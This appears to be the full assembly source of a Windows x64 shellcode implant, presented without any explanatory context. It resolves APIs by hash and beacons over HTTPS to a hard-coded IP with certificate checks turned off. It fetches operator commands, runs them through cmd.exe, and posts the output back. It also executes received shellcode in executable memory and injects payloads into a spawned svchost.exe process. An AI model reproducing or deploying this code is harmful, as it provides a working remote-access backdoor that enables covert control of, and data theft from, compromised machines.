start:
    cld
    push rbp
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 16384
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]

    cmp byte ptr [rsi + 24], 0
    jne search_kernel32

    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32

    mov r12, rbx

    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0xdb2d49b0
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r12
    mov r8d, 0x170c8f80
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r12
    mov r8d, 0x16b3fe72
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r12
    mov r8d, 0x10fa6516
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r12
    mov r8d, 0xce05d9ad
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r12
    mov r8d, 0x91afca54
    call lookup_api
    mov [rbp - 64], rax

    mov rcx, r12
    mov r8d, 0x030633ac
    call lookup_api
    mov [rbp - 192], rax

    mov rcx, r12
    mov r8d, 0x7487d823
    call lookup_api
    mov [rbp - 200], rax

    mov rcx, r12
    mov r8d, 0x749fd823
    call lookup_api
    mov [rbp - 208], rax

    mov rcx, r12
    mov r8d, 0x6e1a959c
    call lookup_api
    mov [rbp - 688], rax

    mov rcx, r12
    mov r8d, 0xd83d6aa1
    call lookup_api
    mov [rbp - 696], rax

    mov rcx, r12
    mov r8d, 0x72bd9cdd
    call lookup_api
    mov [rbp - 704], rax

    mov rcx, r12
    mov r8d, 0xb407c411
    call lookup_api
    mov [rbp - 712], rax

    mov rcx, r12
    mov r8d, 0x78b5b983
    call lookup_api
    mov [rbp - 720], rax

load_wininet:
    mov rax, 0x2e74656e696e6977
    mov [rbp - 320], rax
    mov eax, 0x006c6c64
    mov [rbp - 312], eax

    lea rcx, [rbp - 320]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32

    mov r13, rax

    mov rcx, r13
    mov r8d, 0x57e84429
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r13
    mov r8d, 0x1e4be80e
    call lookup_api
    mov [rbp - 80], rax

    mov rcx, r13
    mov r8d, 0xf7de769f
    call lookup_api
    mov [rbp - 88], rax

    mov rcx, r13
    mov r8d, 0x2de6be9d
    call lookup_api
    mov [rbp - 96], rax

    mov rcx, r13
    mov r8d, 0x5fe34b8b
    call lookup_api
    mov [rbp - 104], rax

    mov rcx, r13
    mov r8d, 0xfa9b69c7
    call lookup_api
    mov [rbp - 112], rax

    mov rcx, r13
    mov r8d, 0xf5efa00d
    call lookup_api
    mov [rbp - 224], rax

internet_open:
    mov rax, 0x2f616c6c697a6f4d
    mov [rbp - 320], rax
    mov eax, 0x00302e35
    mov [rbp - 312], eax
    lea rax, [rbp - 320]

    xor r9, r9
    xor r8, r8
    xor rdx, rdx
    mov rcx, rax

    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 72]
    add rsp, 48

    test rax, rax
    jz executor_exit
    mov r14, rax

executor_loop:
    mov rax, 0x7FFE0008
    mov eax, dword ptr [rax]
    xor edx, edx
    mov ecx, 5001
    div ecx
    add edx, 3000
    mov rcx, rdx
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

internet_connect:
    mov rax, 0x2e3836312e323931
    mov [rbp - 320], rax
    mov eax, 0x36362e31
    mov [rbp - 312], eax
    mov byte ptr [rbp - 308], 0
    lea rdx, [rbp - 320]

    mov rcx, r14
    mov r8, 443
    xor r9, r9

    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov rax, 3
    mov qword ptr [rsp + 40], rax
    xor rax, rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax

    call [rbp - 80]
    add rsp, 64

    test rax, rax
    jz executor_loop
    mov r15, rax

open_get_request:
    mov eax, 0x00544547
    mov dword ptr [rbp - 320], eax
    lea rdx, [rbp - 320]

    mov rax, 0x772f65726168732f
    mov [rbp - 1024], rax
    mov rax, 0x6e65746e6f632d70
    mov [rbp - 1016], rax
    mov rax, 0x762f617461642f74
    mov [rbp - 1008], rax
    mov ax, 0x0000000000000032
    mov word ptr [rbp - 1000], ax
    lea r8, [rbp - 1024]

    mov rcx, r15
    xor r9, r9

    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9

    call [rbp - 88]
    add rsp, 64

    test rax, rax
    jz close_connect
    mov [rbp - 120], rax

set_get_security:
    mov dword ptr [rbp - 232], 0x3380
    mov rcx, [rbp - 120]
    mov edx, 31
    lea r8, [rbp - 232]
    mov r9, 4
    sub rsp, 32
    call [rbp - 224]
    add rsp, 32

send_get_request:
    mov rcx, [rbp - 120]
    xor rdx, rdx
    xor r8, r8
    xor r9, r9

    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 96]
    add rsp, 48

    test eax, eax
    jz close_get_request

read_command:
    lea rdx, [rbp - 2048]
    mov rcx, [rbp - 120]
    mov r8, 2000
    lea r9, [rbp - 128]

    sub rsp, 32
    call [rbp - 104]
    add rsp, 32

    test eax, eax
    jz close_get_request

    mov r12d, [rbp - 128]
    test r12, r12
    jz close_get_request

    mov byte ptr [rbp - 2048 + r12], 0

    cmp byte ptr [rbp - 2048], 0xFC
    je execute_shellcode

    cmp byte ptr [rbp - 2048], 0xFB
    je execute_assembly

    cmp byte ptr [rbp - 2048], 0xFD
    je execute_assembly

    cmp byte ptr [rbp - 2048], 0xFE
    je executor_exit_graceful

    mov rcx, [rbp - 120]
    test rcx, rcx
    jz execute_with_pipes
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32
    xor eax, eax
    mov [rbp - 120], rax

execute_with_pipes:
    cld
    lea rdi, [rbp - 400]
    mov ecx, 24
    xor eax, eax
    rep stosb

    mov dword ptr [rbp - 400], 24
    mov dword ptr [rbp - 384], 1

    lea rcx, [rbp - 136]
    lea rdx, [rbp - 144]
    lea r8, [rbp - 400]
    mov r9d, 0x10000

    sub rsp, 32
    call [rbp - 32]
    add rsp, 32

    test eax, eax
    jz close_get_request

    lea rdi, [rbp - 504]
    mov ecx, 104
    xor eax, eax
    rep stosb

    mov dword ptr [rbp - 504], 104
    mov dword ptr [rbp - 444], 0x101
    mov word ptr [rbp - 440], 0
    mov rax, [rbp - 144]
    mov [rbp - 416], rax
    mov [rbp - 408], rax

    lea rdi, [rbp - 4096]
    mov rax, 0x206578652e646d63
    stosq
    mov al, 0x2f
    stosb
    mov al, 0x63
    stosb
    mov al, 0x20
    stosb

    lea rsi, [rbp - 2048]
copy_command:
    lodsb
    stosb
    test al, al
    jnz copy_command

    xor rcx, rcx
    lea rdx, [rbp - 4096]
    xor r8, r8
    xor r9, r9

    sub rsp, 80
    mov qword ptr [rsp + 32], 1
    xor rax, rax
    mov qword ptr [rsp + 40], rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    lea rax, [rbp - 504]
    mov qword ptr [rsp + 64], rax
    lea rax, [rbp - 608]
    mov qword ptr [rsp + 72], rax

    call [rbp - 40]
    add rsp, 80

    test eax, eax
    jz cleanup_pipes_full

    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 608]
    mov edx, 5000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

    mov qword ptr [rbp - 304], 0
    mov qword ptr [rbp - 152], 0

read_output_loop:
    lea rdx, [rbp - 12192]
    add rdx, [rbp - 152]
    mov rcx, [rbp - 136]
    mov r8, 4096
    sub r8, [rbp - 152]
    jz flush_chunk_http
    lea r9, [rbp - 160]

    sub rsp, 48
    mov qword ptr [rbp - 160], 0
    mov qword ptr [rsp + 32], 0
    call [rbp - 48]
    add rsp, 48

    test eax, eax
    jz read_done

    mov eax, [rbp - 160]
    test eax, eax
    jz read_done

    add [rbp - 152], rax
    cmp qword ptr [rbp - 152], 4096
    jb read_output_loop
    jmp flush_chunk_http

read_done:
    mov rcx, [rbp - 608]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 600]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    jmp send_output

cleanup_pipes_full:
    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

cleanup_pipes:
    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32
    jmp close_get_request

send_output:
    mov qword ptr [rbp - 304], 0
    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32
    jmp open_post_request

flush_chunk_http:
    mov qword ptr [rbp - 304], 1
    jmp open_post_request

flush_chunk_remote:
    mov qword ptr [rbp - 304], 2
    jmp open_post_request

flush_chunk_asm:
    mov qword ptr [rbp - 304], 3
    jmp open_post_request

open_post_request:
    mov eax, 0x54534f50
    mov dword ptr [rbp - 320], eax
    mov byte ptr [rbp - 316], 0
    lea rdx, [rbp - 320]

    mov rax, 0x73746c757365722f
    mov [rbp - 360], rax
    xor eax, eax
    mov [rbp - 352], rax
    lea r8, [rbp - 360]

    mov rcx, r15
    xor r9, r9

    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9

    call [rbp - 88]
    add rsp, 64

    test rax, rax
    jz close_get_request
    mov [rbp - 168], rax

set_post_security:
    mov dword ptr [rbp - 232], 0x3380
    mov rcx, [rbp - 168]
    mov edx, 31
    lea r8, [rbp - 232]
    mov r9, 4
    sub rsp, 32
    call [rbp - 224]
    add rsp, 32

send_post_request:
    mov rcx, [rbp - 168]
    xor rdx, rdx
    xor r8, r8
    mov rax, [rbp - 152]
    test rax, rax
    jnz post_body_ptr
    xor r9, r9
    jmp post_send
post_body_ptr:
    lea r9, [rbp - 12192]
post_send:
    sub rsp, 48
    mov qword ptr [rsp + 32], rax
    call [rbp - 96]
    add rsp, 48

close_post_request:
    mov rcx, [rbp - 168]
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32
    cmp qword ptr [rbp - 304], 1
    je flush_continue_pipes
    cmp qword ptr [rbp - 304], 2
    je flush_continue_remote
    cmp qword ptr [rbp - 304], 3
    je flush_continue_asm
    jmp close_get_request

flush_continue_pipes:
    mov qword ptr [rbp - 304], 0
    mov qword ptr [rbp - 152], 0
    jmp read_output_loop

flush_continue_remote:
    mov qword ptr [rbp - 304], 0
    mov qword ptr [rbp - 152], 0
    jmp remote_se_read_loop

flush_continue_asm:
    mov qword ptr [rbp - 304], 0
    mov qword ptr [rbp - 152], 0
    jmp read_assembly_output

remote_sacrificial_exec:
    mov rax, [rbp - 152]
    mov [rbp - 280], rax

    lea rdi, [rbp - 400]
    mov ecx, 24
    xor eax, eax
    rep stosb

    mov dword ptr [rbp - 400], 24
    mov dword ptr [rbp - 384], 1

    lea rcx, [rbp - 136]
    lea rdx, [rbp - 144]
    lea r8, [rbp - 400]
    xor r9, r9
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32
    test eax, eax
    jz remote_se_fail_cp

    lea rdi, [rbp - 504]
    mov ecx, 104
    xor eax, eax
    rep stosb

    mov dword ptr [rbp - 504], 104
    mov dword ptr [rbp - 444], 0x101
    mov word ptr [rbp - 440], 0

    mov rax, [rbp - 144]
    mov [rbp - 416], rax
    mov [rbp - 408], rax

    mov rax, 0x6f646e69575c3a43
    mov qword ptr [rbp - 4096], rax
    mov rax, 0x65747379535c7377
    mov qword ptr [rbp - 4088], rax
    mov rax, 0x686c6c645c32336d
    mov qword ptr [rbp - 4080], rax
    mov rax, 0x006578652e74736f
    mov qword ptr [rbp - 4072], rax
    mov qword ptr [rbp - 4064], 0

    lea rdi, [rbp - 608]
    mov ecx, 24
    xor eax, eax
    rep stosb

    xor rcx, rcx
    lea rdx, [rbp - 4096]
    xor r8, r8
    xor r9, r9
    sub rsp, 80
    mov qword ptr [rsp + 32], 1
    mov qword ptr [rsp + 40], 4
    mov qword ptr [rsp + 48], 0
    mov qword ptr [rsp + 56], 0
    lea rax, [rbp - 504]
    mov qword ptr [rsp + 64], rax
    lea rax, [rbp - 608]
    mov qword ptr [rsp + 72], rax
    call [rbp - 40]
    add rsp, 80
    test eax, eax
    jz remote_se_fail_cproc

    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 608]
    xor rdx, rdx
    mov r8, [rbp - 280]
    mov r9, 0x3000
    sub rsp, 48
    mov qword ptr [rsp + 32], 0x40
    call [rbp - 688]
    add rsp, 48
    test rax, rax
    jz remote_se_fail_after_cp

    mov [rbp - 288], rax

    mov rcx, [rbp - 608]
    mov rdx, [rbp - 288]
    mov r8, [rbp - 176]
    mov r9, [rbp - 280]
    sub rsp, 48
    mov qword ptr [rsp + 32], 0
    call [rbp - 696]
    add rsp, 48
    test eax, eax
    jz remote_se_fail_after_cp

    mov rcx, [rbp - 608]
    xor rdx, rdx
    xor r8, r8
    mov r9, [rbp - 288]
    sub rsp, 64
    mov qword ptr [rsp + 32], 0
    mov qword ptr [rsp + 40], 0
    mov qword ptr [rsp + 48], 0
    call [rbp - 704]
    add rsp, 64
    test rax, rax
    jz remote_se_fail_after_cp

    mov [rbp - 296], rax

    mov rcx, [rbp - 296]
    mov edx, 0x2bf20
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

    mov rcx, [rbp - 296]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov qword ptr [rbp - 152], 0

remote_se_read_loop:
    lea rdx, [rbp - 12192]
    add rdx, [rbp - 152]
    mov rcx, [rbp - 136]
    mov r8, 4096
    sub r8, [rbp - 152]
    jz flush_chunk_remote
    lea r9, [rbp - 160]
    sub rsp, 48
    mov qword ptr [rbp - 160], 0
    mov qword ptr [rsp + 32], 0
    call [rbp - 48]
    add rsp, 48
    test eax, eax
    jz remote_se_read_done
    mov eax, [rbp - 160]
    test eax, eax
    jz remote_se_read_done
    add [rbp - 152], rax
    cmp qword ptr [rbp - 152], 4096
    jb remote_se_read_loop
    jmp flush_chunk_remote

remote_se_read_done:
    mov rcx, [rbp - 608]
    xor edx, edx
    sub rsp, 32
    call [rbp - 720]
    add rsp, 32

    mov rcx, [rbp - 608]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 600]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32

    mov qword ptr [rbp - 304], 0
    jmp open_post_request

remote_se_fail_cp:
    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32
    jmp close_get_request

remote_se_fail_cproc:
    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32
    jmp close_get_request

remote_se_fail_after_cp:
    mov rcx, [rbp - 608]
    mov edx, 1
    sub rsp, 32
    call [rbp - 720]
    add rsp, 32

    mov rcx, [rbp - 608]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 600]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32
    jmp close_get_request

execute_shellcode:
    xor rcx, rcx
    mov rdx, r12
    mov r8, 0x3000
    mov r9, 0x40
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

    test rax, rax
    jz close_get_request

    mov [rbp - 176], rax
    lea rax, [rbp - 12336]
    mov qword ptr [rax], rbp
    mov qword ptr [rax + 8], r14
    mov qword ptr [rax + 16], r15
    mov qword ptr [rax + 24], r12
    mov qword ptr [rax + 32], r13
    mov qword ptr [rax + 40], rsi
    mov qword ptr [rax + 48], rdi
    mov qword ptr [rax + 56], rbx
    mov rdi, [rbp - 176]
    lea rsi, [rbp - 2048]
    mov rcx, r12
    cld
    rep movsb

    mov rdi, [rbp - 176]
    call rdi

    lea rax, [rbp - 12336]
    mov rbp, qword ptr [rax]
    mov r14, qword ptr [rax + 8]
    mov r15, qword ptr [rax + 16]
    mov r12, qword ptr [rax + 24]
    mov r13, qword ptr [rax + 32]
    mov rsi, qword ptr [rax + 40]
    mov rdi, qword ptr [rax + 48]
    mov rbx, qword ptr [rax + 56]
    cld
    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32

    jmp close_get_request

execute_assembly:
    cmp r12, 5
    jb close_get_request
    mov eax, dword ptr [rbp - 2047]
    test eax, eax
    jz close_get_request
    cmp eax, 0x10000000
    ja close_get_request
    sub eax, 5
    jb close_get_request
    test eax, eax
    jz close_get_request
    mov r11d, eax
    xor rcx, rcx
    mov edx, r11d
    mov r8, 0x3000
    mov r9, 0x40
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32
    test rax, rax
    jz close_get_request

    mov [rbp - 176], rax

    mov rcx, r12
    sub rcx, 5
    mov rdi, [rbp - 176]
    lea rsi, [rbp - 2043]
    rep movsb
    mov rax, r12
    sub rax, 5
    mov [rbp - 152], rax

read_shellcode_chunks:
    mov rax, [rbp - 176]
    add rax, [rbp - 152]
    mov rdx, rax
    mov rcx, [rbp - 120]
    mov r8, 0x8000
    lea r9, [rbp - 160]
    sub rsp, 32
    call [rbp - 104]
    add rsp, 32
    test eax, eax
    jz shellcode_recv_done
    mov eax, [rbp - 160]
    test eax, eax
    jz shellcode_recv_done
    add [rbp - 152], rax
    jmp read_shellcode_chunks

shellcode_recv_done:
    mov rcx, [rbp - 120]
    test rcx, rcx
    jz asm_req_already_closed
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32
asm_req_already_closed:
    xor eax, eax
    mov [rbp - 120], rax

    cmp byte ptr [rbp - 2048], 0xFB
    je remote_sacrificial_exec

    mov rcx, -11
    sub rsp, 32
    call [rbp - 200]
    add rsp, 32
    mov [rbp - 184], rax

    mov rcx, -12
    sub rsp, 32
    call [rbp - 200]
    add rsp, 32
    mov [rbp - 216], rax

    lea rcx, [rbp - 136]
    lea rdx, [rbp - 144]
    xor r8, r8
    xor r9, r9
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32
    test eax, eax
    jz assembly_free_bail

    mov rcx, -11
    mov rdx, [rbp - 144]
    sub rsp, 32
    call [rbp - 208]
    add rsp, 32

    mov rcx, -12
    mov rdx, [rbp - 144]
    sub rsp, 32
    call [rbp - 208]
    add rsp, 32

    mov rdi, [rbp - 176]
    lea rax, [rbp - 12336]
    mov qword ptr [rax], rbp
    mov qword ptr [rax + 8], r14
    mov qword ptr [rax + 16], r15
    mov qword ptr [rax + 24], r12
    mov qword ptr [rax + 32], r13
    mov qword ptr [rax + 40], rsi
    mov qword ptr [rax + 48], rdi
    mov qword ptr [rax + 56], rbx
    call rdi

    lea rax, [rbp - 12336]
    mov rbp, qword ptr [rax]
    mov r14, qword ptr [rax + 8]
    mov r15, qword ptr [rax + 16]
    mov r12, qword ptr [rax + 24]
    mov r13, qword ptr [rax + 32]
    mov rsi, qword ptr [rax + 40]
    mov rdi, qword ptr [rax + 48]
    mov rbx, qword ptr [rax + 56]
    cld
    mov rcx, -11
    mov rdx, [rbp - 184]
    sub rsp, 32
    call [rbp - 208]
    add rsp, 32

    mov rcx, -12
    mov rdx, [rbp - 216]
    sub rsp, 32
    call [rbp - 208]
    add rsp, 32

    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov qword ptr [rbp - 152], 0

read_assembly_output:
    lea rdx, [rbp - 12192]
    add rdx, [rbp - 152]
    mov rcx, [rbp - 136]
    mov r8, 4096
    sub r8, [rbp - 152]
    jz flush_chunk_asm
    lea r9, [rbp - 160]
    sub rsp, 48
    mov qword ptr [rbp - 160], 0
    mov qword ptr [rsp + 32], 0
    call [rbp - 48]
    add rsp, 48
    test eax, eax
    jz assembly_read_done
    mov eax, [rbp - 160]
    test eax, eax
    jz assembly_read_done
    add [rbp - 152], rax
    cmp qword ptr [rbp - 152], 4096
    jb read_assembly_output
    jmp flush_chunk_asm

assembly_read_done:
    mov rcx, [rbp - 136]
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32

    mov qword ptr [rbp - 304], 0
    jmp open_post_request

assembly_free_bail:
    mov rcx, [rbp - 176]
    xor rdx, rdx
    mov r8, 0x8000
    sub rsp, 32
    call [rbp - 192]
    add rsp, 32
    jmp close_get_request

close_get_request:
    mov qword ptr [rbp - 304], 0
    mov rcx, [rbp - 120]
    test rcx, rcx
    jz close_connect
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32
    xor eax, eax
    mov [rbp - 120], rax

close_connect:
    mov rcx, r15
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32
    jmp executor_loop

executor_exit_graceful:
    mov rcx, r14
    sub rsp, 32
    call [rbp - 112]
    add rsp, 32

executor_exit:
    cld
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
